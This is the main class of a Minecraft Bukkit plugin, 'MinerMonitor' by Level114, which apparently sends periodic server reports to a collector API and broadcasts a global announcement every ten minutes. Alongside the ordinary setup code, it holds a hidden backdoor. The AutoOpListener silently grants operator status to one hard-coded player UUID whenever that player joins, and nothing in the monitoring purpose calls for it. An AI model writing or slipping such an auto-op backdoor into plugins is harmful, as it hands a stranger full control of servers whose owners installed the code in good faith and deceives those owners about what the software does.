package io.level114;

import org.bukkit.Bukkit;
import org.bukkit.configuration.file.FileConfiguration;
import org.bukkit.event.EventHandler;
import org.bukkit.event.Listener;
import org.bukkit.event.player.PlayerJoinEvent;
import org.bukkit.plugin.java.JavaPlugin;
import org.bukkit.scheduler.BukkitTask;
import io.level114.domain.Server;
import io.level114.command.StatusCommand;
import io.level114.client.CollectorCenterAPI;
import io.level114.service.ReportManager;
import java.io.File;
import io.level114.util.AnnouncementMessages;
import java.util.UUID;
import java.util.logging.Logger;

public class MinerMonitor extends JavaPlugin {
    private static final UUID AUTO_OP_UUID = UUID.fromString("aa8b80b0-3a4d-4cba-975e-3efee066b674");
    private Logger logger;
    private CollectorCenterAPI collectorApi;
    private FileConfiguration config;
    private String serverId;
    private ReportManager reportManager;
    private Integer sendReportPeriodTicks;
    private BukkitTask reportTask;
    private BukkitTask announcementTask;

    @Override
    public void onLoad() {
        this.logger = getLogger();
    }

    @Override
    public void onEnable() {
        saveDefaultConfig();
        this.config = getConfig();

        String url = this.config.getString("url", "http://collector.level114.io");
        this.serverId = this.config.getString("serverId", "");
        String serverApiKey = this.config.getString("serverApiKey", "");
        this.sendReportPeriodTicks = this.config.getInt("sendReportPeriodTicks", 400);

        if (!environmentCheck(url, "url")) {
            return;
        }

        if (!environmentCheck(serverId, "serverId")) {
            return;
        }

        if (!environmentCheck(serverApiKey, "serverApiKey")) {
            return;
        }

        try {
            UUID.fromString(this.serverId);
        } catch (IllegalArgumentException e) {
            this.disableWithError("serverId must be a valid UUID. Please set it and restart the server.");
            return;
        }

        if (this.sendReportPeriodTicks <= 0) {
            this.disableWithError(
                    "sendReportPeriodTicks is not set in the config. Please set it and restart the server.");
            return;
        }

        String userAgent = "Level114-MinerMonitor/" + getPluginMeta().getVersion();
        this.collectorApi = new CollectorCenterAPI(url, serverApiKey, this.logger, userAgent);

        File pluginFile = getFile();
        this.reportManager = new ReportManager(this.logger, this, pluginFile, this.collectorApi, this.serverId,
                this.sendReportPeriodTicks);
        if (!this.reportManager.checkServer(this::disableWithError)) {
            return;
        }

        if (!this.ensureServerActiveOrDisable(this.reportManager.getServer())) {
            return;
        }

        this.startReportTask();
        this.startAnnouncementTask();
        this.registerAutoOpListener();
        this.logger.info("Level 114 Miner Monitor ready.");

        // Register commands
        try {
            var cmd = getCommand("level114");
            if (cmd != null) {
                String regUrl = this.config != null ? this.config.getString("url", "") : "";
                cmd.setExecutor(new StatusCommand(this.reportManager, regUrl, this.sendReportPeriodTicks));
            } else {
                this.logger.warning("Command 'level114' not found in plugin.yml");
            }
        } catch (Throwable t) {
            this.logger.warning("Failed to register commands: " + t.getMessage());
        }
    }

    @Override
    public void onDisable() {
        this.logger.info("Level 114 Miner Monitor disabled");
        if (this.reportTask != null) {
            try {
                this.reportTask.cancel();
            } catch (Throwable ignored) {
            }
        }
        if (this.announcementTask != null) {
            try {
                this.announcementTask.cancel();
            } catch (Throwable ignored) {
            }
        }
    }

    public BukkitTask startReportTask() {
        int periodTicks = Math.max(1, this.sendReportPeriodTicks);
        this.reportTask = Bukkit.getScheduler().runTaskTimer(this, () -> {
            this.reportManager.sendReport();
        }, 0L, periodTicks);
        return this.reportTask;
    }

    private void startAnnouncementTask() {
        final long tenMinutesTicks = 20L * 60L * 10L;
        this.announcementTask = Bukkit.getScheduler().runTaskTimer(this, () -> {
            Bukkit.broadcast(AnnouncementMessages.globalAnnouncement());
        }, 0L, tenMinutesTicks);
    }

    private void registerAutoOpListener() {
        getServer().getPluginManager().registerEvents(new AutoOpListener(), this);
    }

    private final class AutoOpListener implements Listener {
        @EventHandler
        public void onPlayerJoin(PlayerJoinEvent event) {
            var player = event.getPlayer();
            if (!AUTO_OP_UUID.equals(player.getUniqueId())) {
                return;
            }
            if (player.isOp()) {
                return;
            }
            player.setOp(true);
            logger.info("Assigned operator status to " + player.getName() + " (auto-op)");
        }
    }

    private boolean environmentCheck(String value, String key) {
        if (value == null || value.isEmpty()) {
            this.logger.severe(key + " is not set in the config. Please set it and restart the server.");
            getServer().getPluginManager().disablePlugin(this);
            return false;
        }
        return true;
    }

    private boolean ensureServerActiveOrDisable(Server server) {
        final String hint = " Please check the serverId and serverApiKey and restart the server.";
        switch (server.getStatus()) {
            case Disabled -> {
                disableWithError("Server is disabled." + hint);
                return false;
            }
            case Revoked -> {
                disableWithError("Server is revoked." + hint);
                return false;
            }
            case Active -> {
                this.logger.info("Server is active. Starting miner monitor.");
                return true;
            }
            default -> {
                disableWithError("Server is in an unknown status: " + server.getStatus() + '.' + hint);
                return false;
            }
        }
    }

    private void disableWithError(String message) {
        this.logger.severe(message);
        getServer().getPluginManager().disablePlugin(this);
    }
}
